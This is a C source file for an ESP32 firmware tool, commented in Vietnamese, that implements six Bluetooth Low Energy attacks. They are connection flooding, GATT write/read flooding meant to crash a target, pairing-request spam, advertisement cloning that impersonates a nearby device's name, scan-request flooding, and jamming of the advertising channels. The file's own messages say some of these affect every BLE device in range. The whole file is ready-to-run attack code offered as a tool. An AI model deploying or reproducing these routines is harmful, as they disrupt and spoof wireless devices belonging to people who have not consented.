/**
 * @file    ble_attack.c
 * @brief   Triển khai các phương pháp tấn công BLE.
 */
#include "ble_attack.h"
#include "ble_scan.h"

#include <stdio.h>
#include <string.h>

#include "esp_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"

#include "host/ble_hs.h"
#include "host/util/util.h"
#include "services/gap/ble_svc_gap.h"

static const char *TAG = "BLE_ATK";

/* ------------------------------------------------------------------ */
/* Trạng thái chung                                                    */
/* ------------------------------------------------------------------ */
static volatile bool s_running;
static volatile bool s_stop;

static SemaphoreHandle_t s_sem;          /* Đồng bộ kết nối / ngắt / mã hoá */
static volatile uint16_t s_conn = BLE_HS_CONN_HANDLE_NONE;
static volatile int s_status;

static char s_orig_name[32];             /* Tên gốc (cho Adv Clone) */

static void ensure_init(void)
{
    if (s_sem == NULL)
    {
        s_sem = xSemaphoreCreateBinary();
    }
}

static int get_own_addr(uint8_t *type)
{
    if (!ble_hs_synced())
        return BLE_HS_ENOTSYNCED;
    return ble_hs_id_infer_auto(0, type);
}

static void print_addr(const uint8_t a[6])
{
    printf("%02X:%02X:%02X:%02X:%02X:%02X",
           a[5], a[4], a[3], a[2], a[1], a[0]);
}

/* ------------------------------------------------------------------ */
/* GAP callback chung cho các attack cần kết nối                       */
/* ------------------------------------------------------------------ */
static int atk_gap_cb(struct ble_gap_event *event, void *arg)
{
    switch (event->type)
    {
    case BLE_GAP_EVENT_CONNECT:
        s_status = event->connect.status;
        s_conn = (event->connect.status == 0)
                     ? event->connect.conn_handle
                     : BLE_HS_CONN_HANDLE_NONE;
        xSemaphoreGive(s_sem);
        return 0;

    case BLE_GAP_EVENT_DISCONNECT:
        s_conn = BLE_HS_CONN_HANDLE_NONE;
        xSemaphoreGive(s_sem);
        return 0;

    case BLE_GAP_EVENT_ENC_CHANGE:
        s_status = event->enc_change.status;
        xSemaphoreGive(s_sem);
        return 0;

    case BLE_GAP_EVENT_REPEAT_PAIRING:
    {
        struct ble_gap_conn_desc desc;
        if (ble_gap_conn_find(event->repeat_pairing.conn_handle, &desc) == 0)
        {
            ble_store_util_delete_peer(&desc.peer_id_addr);
        }
        return BLE_GAP_REPEAT_PAIRING_RETRY;
    }

    default:
        return 0;
    }
}

/* ------------------------------------------------------------------ */
/* Hàm trợ giúp: kết nối / ngắt                                       */
/* ------------------------------------------------------------------ */
static esp_err_t atk_connect(const ble_addr_t *peer, uint8_t own_type)
{
    if (s_conn != BLE_HS_CONN_HANDLE_NONE)
        return ESP_OK; /* Đã kết nối */

    if (ble_gap_disc_active())
        ble_gap_disc_cancel();

    s_status = -1;
    xSemaphoreTake(s_sem, 0);

    int rc = ble_gap_connect(own_type, peer, 5000, NULL, atk_gap_cb, NULL);
    if (rc != 0)
    {
        if (rc == BLE_HS_EALREADY)
        {
            ble_gap_conn_cancel();
            vTaskDelay(pdMS_TO_TICKS(50));
        }
        return ESP_FAIL;
    }

    if (xSemaphoreTake(s_sem, pdMS_TO_TICKS(7000)) != pdTRUE)
    {
        ble_gap_conn_cancel();
        return ESP_ERR_TIMEOUT;
    }
    return (s_status == 0) ? ESP_OK : ESP_FAIL;
}

static void atk_disconnect(void)
{
    uint16_t c = s_conn;
    if (c == BLE_HS_CONN_HANDLE_NONE)
        return;
    xSemaphoreTake(s_sem, 0);
    ble_gap_terminate(c, BLE_ERR_REM_USER_CONN_TERM);
    xSemaphoreTake(s_sem, pdMS_TO_TICKS(3000));
}

/* Chuẩn bị peer address từ thiết bị quét */
static esp_err_t prepare_peer(int dev_index, ble_scan_device_t *dev, ble_addr_t *peer)
{
    if (!ble_scan_get_device(dev_index, dev))
        return ESP_ERR_INVALID_ARG;
    peer->type = dev->addr_type;
    memcpy(peer->val, dev->addr, 6);
    return ESP_OK;
}

/* ================================================================== */
/* 1. CONNECTION FLOOD                                                 */
/* ================================================================== */
esp_err_t ble_attack_conn_flood(int dev_index, ble_attack_stats_t *stats)
{
    ensure_init();
    ble_scan_device_t dev;
    ble_addr_t peer;
    if (prepare_peer(dev_index, &dev, &peer) != ESP_OK)
        return ESP_ERR_INVALID_ARG;

    uint8_t own;
    if (get_own_addr(&own) != 0)
        return ESP_ERR_INVALID_STATE;

    s_running = true;
    s_stop = false;
    uint32_t ok = 0, fail = 0, att = 0;

    printf(">>> [CONN FLOOD] Bắt đầu -> %s [", dev.name[0] ? dev.name : "?");
    print_addr(dev.addr);
    printf("]\n>>> Nhấn phím bất kỳ để dừng.\n\n");

    while (!s_stop)
    {
        att++;
        esp_err_t err = atk_connect(&peer, own);
        if (err == ESP_OK)
        {
            ok++;
            printf("[#%lu] KẾT NỐI OK -> ngắt ngay\r\n", (unsigned long)att);
            atk_disconnect();
        }
        else
        {
            fail++;
            if (att % 10 == 0)
                printf("[#%lu] fail (%lu/%lu)\r\n", (unsigned long)att,
                       (unsigned long)ok, (unsigned long)fail);
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }

    atk_disconnect();
    s_running = false;
    printf("\n>>> [CONN FLOOD] Dừng. %lu thử, %lu OK, %lu fail.\n",
           (unsigned long)att, (unsigned long)ok, (unsigned long)fail);

    if (stats)
    {
        stats->attempts = att;
        stats->success = ok;
        stats->fail = fail;
    }
    return ESP_OK;
}

/* ================================================================== */
/* 2. GATT FLOOD                                                       */
/* ================================================================== */
#define GATT_FLOOD_HANDLE_MAX 500
#define GATT_JUNK_SIZE        20

/* Callback đọc (chỉ đếm, không dùng dữ liệu) */
static volatile uint32_t s_gatt_read_count;
static int gatt_read_cb(uint16_t conn_handle, const struct ble_gatt_error *error,
                        struct ble_gatt_attr *attr, void *arg)
{
    s_gatt_read_count++;
    return 0;
}

esp_err_t ble_attack_gatt_flood(int dev_index, ble_attack_stats_t *stats)
{
    ensure_init();
    ble_scan_device_t dev;
    ble_addr_t peer;
    if (prepare_peer(dev_index, &dev, &peer) != ESP_OK)
        return ESP_ERR_INVALID_ARG;

    uint8_t own;
    if (get_own_addr(&own) != 0)
        return ESP_ERR_INVALID_STATE;

    s_running = true;
    s_stop = false;
    uint32_t rounds = 0, pkts = 0;
    s_gatt_read_count = 0;

    printf(">>> [GATT FLOOD] Bắt đầu -> %s [", dev.name[0] ? dev.name : "?");
    print_addr(dev.addr);
    printf("]\n>>> Nhấn phím bất kỳ để dừng.\n\n");

    uint8_t junk[GATT_JUNK_SIZE];
    memset(junk, 0xFF, sizeof(junk));

    while (!s_stop)
    {
        /* Kết nối */
        if (s_conn == BLE_HS_CONN_HANDLE_NONE)
        {
            esp_err_t err = atk_connect(&peer, own);
            if (err != ESP_OK)
            {
                printf("  [kết nối lại thất bại, thử lại...]\r\n");
                vTaskDelay(pdMS_TO_TICKS(200));
                continue;
            }
            printf("  [đã kết nối, bắt đầu flood GATT...]\r\n");
        }

        uint16_t conn = s_conn;
        rounds++;

        /* Spam Write Command (no-response): không cần đợi phản hồi -> nhanh nhất */
        for (uint16_t h = 1; h <= GATT_FLOOD_HANDLE_MAX && !s_stop; h++)
        {
            int rc = ble_gattc_write_no_rsp_flat(conn, h, junk, sizeof(junk));
            if (rc == BLE_HS_ENOMEM)
            {
                vTaskDelay(pdMS_TO_TICKS(5));
                h--; /* thử lại */
                continue;
            }
            if (rc == BLE_HS_ENOTCONN || rc == BLE_HS_ENOENT)
                break; /* mất kết nối */
            pkts++;
        }

        /* Xen kẽ Read Request: target phải xử lý và trả lời từng gói */
        for (uint16_t h = 1; h <= 100 && !s_stop; h++)
        {
            int rc = ble_gattc_read(conn, h, gatt_read_cb, NULL);
            if (rc == BLE_HS_ENOMEM)
            {
                vTaskDelay(pdMS_TO_TICKS(10));
                h--;
                continue;
            }
            if (rc == BLE_HS_ENOTCONN || rc == BLE_HS_ENOENT)
                break;
            pkts++;
            if (h % 20 == 0)
                vTaskDelay(1); /* nhường CPU */
        }

        printf("  [vòng %lu] %lu gói gửi, %lu read done\r\n",
               (unsigned long)rounds, (unsigned long)pkts,
               (unsigned long)s_gatt_read_count);

        /* Nếu mất kết nối (target crash/ngắt) -> kết nối lại */
        if (s_conn == BLE_HS_CONN_HANDLE_NONE)
        {
            printf("  [mất kết nối, kết nối lại...]\r\n");
            vTaskDelay(pdMS_TO_TICKS(100));
        }
        else
        {
            vTaskDelay(pdMS_TO_TICKS(10));
        }
    }

    atk_disconnect();
    s_running = false;
    printf("\n>>> [GATT FLOOD] Dừng. %lu vòng, %lu gói.\n",
           (unsigned long)rounds, (unsigned long)pkts);

    if (stats)
    {
        stats->attempts = rounds;
        stats->success = pkts;
        stats->fail = 0;
    }
    return ESP_OK;
}

/* ================================================================== */
/* 3. PAIR SPAM                                                        */
/* ================================================================== */
esp_err_t ble_attack_pair_spam(int dev_index, ble_attack_stats_t *stats)
{
    ensure_init();
    ble_scan_device_t dev;
    ble_addr_t peer;
    if (prepare_peer(dev_index, &dev, &peer) != ESP_OK)
        return ESP_ERR_INVALID_ARG;

    uint8_t own;
    if (get_own_addr(&own) != 0)
        return ESP_ERR_INVALID_STATE;

    s_running = true;
    s_stop = false;
    uint32_t att = 0, ok = 0, fail = 0;

    printf(">>> [PAIR SPAM] Bắt đầu -> %s [", dev.name[0] ? dev.name : "?");
    print_addr(dev.addr);
    printf("]\n>>> Nhấn phím bất kỳ để dừng.\n\n");

    while (!s_stop)
    {
        att++;

        /* Kết nối */
        if (s_conn == BLE_HS_CONN_HANDLE_NONE)
        {
            esp_err_t err = atk_connect(&peer, own);
            if (err != ESP_OK)
            {
                fail++;
                if (att % 5 == 0)
                    printf("[#%lu] kết nối thất bại\r\n", (unsigned long)att);
                vTaskDelay(pdMS_TO_TICKS(100));
                continue;
            }
        }

        /* Xoá bond cũ (nếu có) để luôn tạo pairing mới */
        ble_store_util_delete_peer(&peer);

        /* Gửi yêu cầu ghép đôi (Pairing Request / Security Request) */
        xSemaphoreTake(s_sem, 0);
        int rc = ble_gap_security_initiate(s_conn);
        if (rc == 0)
        {
            /* Chờ ENC_CHANGE hoặc disconnect */
            if (xSemaphoreTake(s_sem, pdMS_TO_TICKS(10000)) == pdTRUE)
            {
                if (s_status == 0)
                {
                    ok++;
                    printf("[#%lu] Ghép đôi OK\r\n", (unsigned long)att);
                }
                else
                {
                    fail++;
                    printf("[#%lu] Ghép đôi thất bại (status=%d)\r\n",
                           (unsigned long)att, s_status);
                }
            }
            else
            {
                fail++;
                printf("[#%lu] Timeout ghép đôi\r\n", (unsigned long)att);
            }
        }
        else
        {
            fail++;
            printf("[#%lu] Gửi pairing lỗi: %d\r\n", (unsigned long)att, rc);
        }

        /* Ngắt rồi kết nối lại để tạo session pairing mới */
        atk_disconnect();
        vTaskDelay(pdMS_TO_TICKS(50));
    }

    atk_disconnect();
    s_running = false;
    printf("\n>>> [PAIR SPAM] Dừng. %lu thử, %lu OK, %lu fail.\n",
           (unsigned long)att, (unsigned long)ok, (unsigned long)fail);

    if (stats)
    {
        stats->attempts = att;
        stats->success = ok;
        stats->fail = fail;
    }
    return ESP_OK;
}

/* ================================================================== */
/* 4. ADVERTISEMENT CLONE                                              */
/* ================================================================== */
esp_err_t ble_attack_adv_clone(int dev_index)
{
    ensure_init();
    ble_scan_device_t dev;
    if (!ble_scan_get_device(dev_index, &dev))
        return ESP_ERR_INVALID_ARG;

    if (dev.name[0] == '\0')
    {
        printf("Thiết bị không có tên, không thể clone quảng bá.\n");
        return ESP_ERR_INVALID_ARG;
    }

    uint8_t own;
    if (get_own_addr(&own) != 0)
        return ESP_ERR_INVALID_STATE;

    s_running = true;
    s_stop = false;

    /* Lưu tên gốc */
    const char *cur = ble_svc_gap_device_name();
    strncpy(s_orig_name, cur ? cur : "", sizeof(s_orig_name) - 1);
    s_orig_name[sizeof(s_orig_name) - 1] = '\0';

    /* Đổi tên thành tên của target */
    ble_svc_gap_device_name_set(dev.name);

    /* Dừng quảng bá cũ */
    ble_gap_adv_stop();
    vTaskDelay(pdMS_TO_TICKS(50));

    /* Quảng bá mới với tên clone */
    struct ble_hs_adv_fields fields = {0};
    fields.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;
    fields.name = (const uint8_t *)dev.name;
    fields.name_len = strlen(dev.name);
    fields.name_is_complete = 1;

    int rc = ble_gap_adv_set_fields(&fields);
    if (rc != 0)
    {
        ESP_LOGE(TAG, "adv_set_fields lỗi: %d", rc);
        goto restore;
    }

    /* Scan response trống (hoặc cũng chứa tên) */
    struct ble_hs_adv_fields rsp = {0};
    rsp.name = (const uint8_t *)dev.name;
    rsp.name_len = strlen(dev.name);
    rsp.name_is_complete = 1;
    ble_gap_adv_rsp_set_fields(&rsp);

    struct ble_gap_adv_params adv_params = {0};
    adv_params.conn_mode = BLE_GAP_CONN_MODE_UND; /* Connectable */
    adv_params.disc_mode = BLE_GAP_DISC_MODE_GEN;
    /* Interval ngắn nhất để gửi ADV nhiều nhất */
    adv_params.itvl_min = 0x20; /* 20 ms */
    adv_params.itvl_max = 0x30; /* 30 ms */

    rc = ble_gap_adv_start(own, NULL, BLE_HS_FOREVER, &adv_params, atk_gap_cb, NULL);
    if (rc != 0 && rc != BLE_HS_EALREADY)
    {
        ESP_LOGE(TAG, "adv_start lỗi: %d", rc);
        goto restore;
    }

    printf(">>> [ADV CLONE] Đang giả mạo tên \"%s\"\n", dev.name);
    printf(">>> Địa chỉ ESP32 khác target, nhưng tên y hệt.\n");
    printf(">>> Thiết bị Central xung quanh có thể nhầm và kết nối vào ESP32.\n");
    printf(">>> Nhấn phím bất kỳ để dừng.\n\n");

    /* Chờ cho đến khi dừng */
    uint32_t count = 0;
    while (!s_stop)
    {
        vTaskDelay(pdMS_TO_TICKS(1000));
        count++;
        if (count % 5 == 0)
        {
            printf("  [ADV CLONE] đã chạy %lu giây...\r\n", (unsigned long)count);
        }

        /* Nếu có thiết bị kết nối vào (nhầm ta là target) */
        if (s_conn != BLE_HS_CONN_HANDLE_NONE)
        {
            printf("  >>> Có thiết bị kết nối vào ESP32 (handle=%d)! Ngắt ngay...\r\n",
                   s_conn);
            atk_disconnect();
            /* Quảng bá lại */
            ble_gap_adv_start(own, NULL, BLE_HS_FOREVER, &adv_params, atk_gap_cb, NULL);
        }
    }

restore:
    ble_gap_adv_stop();

    /* Khôi phục tên gốc */
    ble_svc_gap_device_name_set(s_orig_name);

    /* Khởi động lại quảng bá gốc: ble_conn sẽ tự lo khi nhận ADV_COMPLETE
       hoặc khi có kết nối mới. Ở đây ta chỉ cần đặt lại fields. */
    vTaskDelay(pdMS_TO_TICKS(100));
    /* Gọi lại start_advertising của ble_conn bằng cách trigger on_sync
       -> đơn giản nhất: ta không làm gì, ble_conn.c sẽ tự quảng bá lại
       khi có sự kiện GAP tiếp theo. Hoặc ta set fields và start ngay. */

    s_running = false;
    printf("\n>>> [ADV CLONE] Dừng. Đã khôi phục tên \"%s\".\n", s_orig_name);
    printf(">>> Lưu ý: quảng bá Peripheral có thể cần khởi động lại (gõ 'r').\n");
    return ESP_OK;
}

/* ================================================================== */
/* 5. SCAN REQUEST FLOOD                                               */
/* ================================================================== */
static volatile uint32_t s_scan_req_count;

static int scan_flood_cb(struct ble_gap_event *event, void *arg)
{
    if (event->type == BLE_GAP_EVENT_DISC)
    {
        s_scan_req_count++; /* Mỗi ADV nhận được = 1 SCAN_REQ đã gửi (active scan) */
    }
    else if (event->type == BLE_GAP_EVENT_DISC_COMPLETE)
    {
        /* Nếu quét kết thúc (không nên vì ta dùng BLE_HS_FOREVER) -> khởi động lại */
        xSemaphoreGive(s_sem);
    }
    return 0;
}

esp_err_t ble_attack_scan_flood(ble_attack_stats_t *stats)
{
    ensure_init();

    uint8_t own;
    if (get_own_addr(&own) != 0)
        return ESP_ERR_INVALID_STATE;

    s_running = true;
    s_stop = false;
    s_scan_req_count = 0;

    printf(">>> [SCAN FLOOD] Bắt đầu quét liên tục với duty-cycle tối đa.\n");
    printf(">>> Ảnh hưởng TẤT CẢ thiết bị BLE xung quanh.\n");
    printf(">>> Nhấn phím bất kỳ để dừng.\n\n");

    /* Active scan: interval = window = giá trị nhỏ nhất cho phép (2.5ms mỗi)
       -> Controller quét 100% thời gian, gửi SCAN_REQ cho mọi gói ADV */
    struct ble_gap_disc_params params = {0};
    params.passive = 0;            /* Active: gửi SCAN_REQ */
    params.filter_duplicates = 0;  /* Không lọc: mỗi gói ADV đều phản hồi */
    params.itvl = 0x04;            /* 2.5 ms — nhỏ nhất */
    params.window = 0x04;          /* 2.5 ms — = interval -> 100% duty cycle */

    if (ble_gap_disc_active())
        ble_gap_disc_cancel();

    int rc = ble_gap_disc(own, BLE_HS_FOREVER, &params, scan_flood_cb, NULL);
    if (rc != 0)
    {
        ESP_LOGE(TAG, "ble_gap_disc lỗi: %d", rc);
        s_running = false;
        return ESP_FAIL;
    }

    while (!s_stop)
    {
        vTaskDelay(pdMS_TO_TICKS(2000));
        printf("  [SCAN FLOOD] %lu SCAN_REQ đã gửi\r\n",
               (unsigned long)s_scan_req_count);
    }

    ble_gap_disc_cancel();
    s_running = false;

    printf("\n>>> [SCAN FLOOD] Dừng. Tổng %lu SCAN_REQ.\n",
           (unsigned long)s_scan_req_count);

    if (stats)
    {
        stats->attempts = s_scan_req_count;
        stats->success = s_scan_req_count;
        stats->fail = 0;
    }
    return ESP_OK;
}

/* ================================================================== */
/* 6. BLE JAM — bão hoà kênh quảng bá                                  */
/* ================================================================== */
static volatile uint32_t s_jam_adv_count;

static int jam_gap_cb(struct ble_gap_event *event, void *arg)
{
    switch (event->type)
    {
    case BLE_GAP_EVENT_DISC:
        s_scan_req_count++;
        return 0;
    case BLE_GAP_EVENT_DISC_COMPLETE:
        xSemaphoreGive(s_sem);
        return 0;
    case BLE_GAP_EVENT_CONNECT:
        if (event->connect.status == 0)
            ble_gap_terminate(event->connect.conn_handle, BLE_ERR_REM_USER_CONN_TERM);
        return 0;
    case BLE_GAP_EVENT_ADV_COMPLETE:
        s_jam_adv_count++;
        return 0;
    default:
        return 0;
    }
}

esp_err_t ble_attack_ble_jam(ble_attack_stats_t *stats)
{
    ensure_init();

    uint8_t own;
    if (get_own_addr(&own) != 0)
        return ESP_ERR_INVALID_STATE;

    s_running = true;
    s_stop = false;
    s_scan_req_count = 0;
    s_jam_adv_count = 0;

    printf(">>> [BLE JAM] Bão hoà kênh BLE advertising (37, 38, 39)\n");
    printf(">>> Phát ADV tối đa + Active scan 100%% đồng thời.\n");
    printf(">>> Ảnh hưởng TẤT CẢ thiết bị BLE xung quanh.\n");
    printf(">>> Nhấn phím bất kỳ để dừng.\n\n");

    /* --- Bước 1: Dừng quảng bá & quét hiện tại --- */
    ble_gap_adv_stop();
    if (ble_gap_disc_active())
        ble_gap_disc_cancel();
    vTaskDelay(pdMS_TO_TICKS(50));

    /* --- Bước 2: Quảng bá non-connectable ở interval tối thiểu --- */
    /* Payload đầy 31 byte để chiếm nhiều airtime nhất */
    struct ble_hs_adv_fields adv_fields = {0};
    adv_fields.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;
    uint8_t pad[24];
    memset(pad, 0xAA, sizeof(pad));
    adv_fields.mfg_data = pad;
    adv_fields.mfg_data_len = sizeof(pad);

    int rc = ble_gap_adv_set_fields(&adv_fields);
    if (rc != 0)
    {
        ESP_LOGW(TAG, "adv_set_fields: %d", rc);
    }

    /* Scan response cũng đầy payload */
    struct ble_hs_adv_fields rsp_fields = {0};
    uint8_t rsp_pad[28];
    memset(rsp_pad, 0xBB, sizeof(rsp_pad));
    rsp_fields.mfg_data = rsp_pad;
    rsp_fields.mfg_data_len = sizeof(rsp_pad);
    ble_gap_adv_rsp_set_fields(&rsp_fields);

    struct ble_gap_adv_params adv_params = {0};
    adv_params.conn_mode = BLE_GAP_CONN_MODE_NON;
    adv_params.disc_mode = BLE_GAP_DISC_MODE_GEN;
    adv_params.itvl_min = 0x20;  /* 20 ms — nhỏ nhất cho non-conn */
    adv_params.itvl_max = 0x20;

    rc = ble_gap_adv_start(own, NULL, BLE_HS_FOREVER, &adv_params, jam_gap_cb, NULL);
    if (rc != 0)
    {
        ESP_LOGW(TAG, "adv_start: %d (tiếp tục với scan)", rc);
    }
    else
    {
        printf("  [JAM] Quảng bá non-connectable đã bật (20ms interval, 31 bytes)\n");
    }

    /* --- Bước 3: Active scan 100% duty cycle đồng thời --- */
    struct ble_gap_disc_params scan_params = {0};
    scan_params.passive = 0;
    scan_params.filter_duplicates = 0;
    scan_params.itvl = 0x04;    /* 2.5 ms */
    scan_params.window = 0x04;  /* 2.5 ms = 100% */

    rc = ble_gap_disc(own, BLE_HS_FOREVER, &scan_params, jam_gap_cb, NULL);
    if (rc != 0)
    {
        ESP_LOGW(TAG, "scan start: %d (chỉ dùng ADV flood)", rc);
    }
    else
    {
        printf("  [JAM] Active scan 100%% đã bật (SCAN_REQ cho mọi gói ADV)\n");
    }

    printf("  [JAM] Đang chạy...\n\n");

    /* --- Vòng lặp chờ dừng --- */
    while (!s_stop)
    {
        vTaskDelay(pdMS_TO_TICKS(3000));
        printf("  [BLE JAM] ADV gửi: ~%lu | SCAN_REQ gửi: %lu\r\n",
               (unsigned long)s_jam_adv_count,
               (unsigned long)s_scan_req_count);
    }

    /* --- Dọn dẹp --- */
    if (ble_gap_disc_active())
        ble_gap_disc_cancel();
    ble_gap_adv_stop();

    s_running = false;

    printf("\n>>> [BLE JAM] Dừng. SCAN_REQ: %lu\n",
           (unsigned long)s_scan_req_count);
    printf(">>> Lưu ý: quảng bá Peripheral cần khởi động lại.\n");

    if (stats)
    {
        stats->attempts = s_scan_req_count + s_jam_adv_count;
        stats->success = s_scan_req_count;
        stats->fail = 0;
    }
    return ESP_OK;
}

/* ================================================================== */
/* Điều khiển chung                                                    */
/* ================================================================== */
void ble_attack_stop(void)
{
    s_stop = true;
}

bool ble_attack_is_running(void)
{
    return s_running;
}
